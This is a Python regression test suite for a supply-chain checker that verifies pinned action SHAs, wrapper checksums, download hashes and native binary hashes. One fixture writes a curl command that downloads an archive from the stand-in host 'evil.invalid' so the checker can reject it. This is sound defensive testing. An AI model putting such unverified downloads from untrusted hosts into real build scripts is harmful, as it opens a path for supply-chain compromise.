#!/usr/bin/env python3
"""[P-39] Regression tests for scripts/check_supply_chain.py."""
import hashlib
import json
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path

REPO_ROOT = Path(__file__).resolve().parents[2]
SCRIPT = REPO_ROOT / "scripts" / "check_supply_chain.py"
WRAPPER_SHA = "f397b287023acdba1e9f6fc5ea72d22dd63669d59ed4a289a29b1a76eee151c6"
PINNED_ACTION = "actions/checkout@11d5960a326750d5838078e36cf38b85af677262"


class TestCheckSupplyChain(unittest.TestCase):
    def run_check(self, root: Path):
        return subprocess.run(
            [sys.executable, str(SCRIPT), "--root", str(root)],
            capture_output=True,
            text=True,
        )

    def make_fixture(self, root: Path, *, action: str = PINNED_ACTION,
                     wrapper_sha: str = WRAPPER_SHA,
                     download_sha: str | None = None,
                     binary_bytes: bytes = b"binary",
                     runtime_sha: str | None = None):
        (root / ".github/workflows").mkdir(parents=True)
        (root / ".github/workflows/test.yml").write_text(
            f"jobs:\n  x:\n    steps:\n      - uses: {action}\n", encoding="utf-8"
        )
        wrapper = root / "src/android/gradle/wrapper/gradle-wrapper.properties"
        wrapper.parent.mkdir(parents=True)
        wrapper.write_text(
            "distributionUrl=https\\://services.gradle.org/distributions/gradle-8.11.1-bin.zip\n"
            f"distributionSha256Sum={wrapper_sha}\n",
            encoding="utf-8",
        )
        download = hashlib.sha256(b"payload").hexdigest()
        script = root / "deps/build_x.sh"
        script.parent.mkdir(parents=True)
        script.write_text(
            'URL="https://example.invalid/file.tar.gz"\n'
            f'SHA="{download_sha or download}"\n'
            'verify_sha256 "$file" "$SHA"\n',
            encoding="utf-8",
        )
        binary = root / "src/android/app/src/main/jniLibs/arm64-v8a/test.so"
        binary.parent.mkdir(parents=True)
        binary.write_bytes(binary_bytes)
        binary_sha = hashlib.sha256(binary_bytes).hexdigest()
        source = root / "src/android/app/src/main/java/com/openminis/app/sandbox/NativeSearch.kt"
        source.parent.mkdir(parents=True)
        source.write_text(
            f'const val TEST_SHA = "{runtime_sha or binary_sha}"\n', encoding="utf-8"
        )
        pins = {
            "schema": 1,
            "gradle_wrapper": {
                "version": "8.11.1",
                "sha256": WRAPPER_SHA,
                "file": "src/android/gradle/wrapper/gradle-wrapper.properties",
            },
            "downloads": [{
                "id": "demo",
                "url": "https://example.invalid/file.tar.gz",
                "sha256": download,
                "script": "deps/build_x.sh",
            }],
            "native_binaries": [{
                "path": "src/android/app/src/main/jniLibs/arm64-v8a/test.so",
                "name": "demo",
                "sha256": binary_sha,
                "runtime_constant": "TEST_SHA",
            }],
        }
        pins_path = root / "config/supply-chain/pins.json"
        pins_path.parent.mkdir(parents=True)
        pins_path.write_text(json.dumps(pins), encoding="utf-8")

    def test_clean_fixture_passes(self):
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            self.make_fixture(root)
            result = self.run_check(root)
            self.assertEqual(result.returncode, 0, result.stderr)
            self.assertIn("supply-chain pin check OK", result.stdout)

    def test_unpinned_action_fails(self):
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            self.make_fixture(root, action="actions/checkout@v4")
            result = self.run_check(root)
            self.assertNotEqual(result.returncode, 0)
            self.assertIn("not pinned to a 40-char commit SHA", result.stderr)

    def test_wrapper_checksum_mismatch_fails(self):
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            self.make_fixture(root, wrapper_sha="0" * 64)
            result = self.run_check(root)
            self.assertNotEqual(result.returncode, 0)
            self.assertIn("distributionSha256Sum mismatch", result.stderr)

    def test_download_without_verify_or_wrong_sha_fails(self):
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            self.make_fixture(root, download_sha="0" * 64)
            result = self.run_check(root)
            self.assertNotEqual(result.returncode, 0)
            self.assertIn("pinned SHA-256 for demo is not embedded", result.stderr)

    def test_unapproved_download_host_fails(self):
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            self.make_fixture(root)
            (root / "scripts").mkdir()
            (root / "scripts/prepare_demo.sh").write_text(
                'curl -fsSL -o /tmp/x "https://evil.invalid/x.tar.gz"\n', encoding="utf-8"
            )
            result = self.run_check(root)
            self.assertNotEqual(result.returncode, 0)
            self.assertIn("evil.invalid", result.stderr)

    def test_native_binary_and_runtime_constant_mismatch_fails(self):
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            self.make_fixture(root, runtime_sha="0" * 64)
            result = self.run_check(root)
            self.assertNotEqual(result.returncode, 0)
            self.assertIn("does not match pinned sha256", result.stderr)

    def test_checksum_helper_accepts_good_and_rejects_bad(self):
        tmp = Path(tempfile.mkdtemp())
        try:
            file = tmp / "abc"
            file.write_bytes(b"abc")
            good = "ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad"
            cmd = ". scripts/lib/checksum.sh; verify_sha256 \"$1\" \"$2\" test"
            ok = subprocess.run(
                ["bash", "-c", cmd, "_", str(file), good],
                cwd=REPO_ROOT, capture_output=True, text=True,
            )
            self.assertEqual(ok.returncode, 0, ok.stderr)
            bad = subprocess.run(
                ["bash", "-c", cmd, "_", str(file), "0" * 64],
                cwd=REPO_ROOT, capture_output=True, text=True,
            )
            self.assertNotEqual(bad.returncode, 0)
            self.assertIn("SHA-256 mismatch", bad.stderr)
        finally:
            file.unlink(missing_ok=True)
            tmp.rmdir()

    def test_repository_passes(self):
        result = self.run_check(REPO_ROOT)
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertIn("supply-chain pin check OK", result.stdout)


if __name__ == "__main__":
    unittest.main()
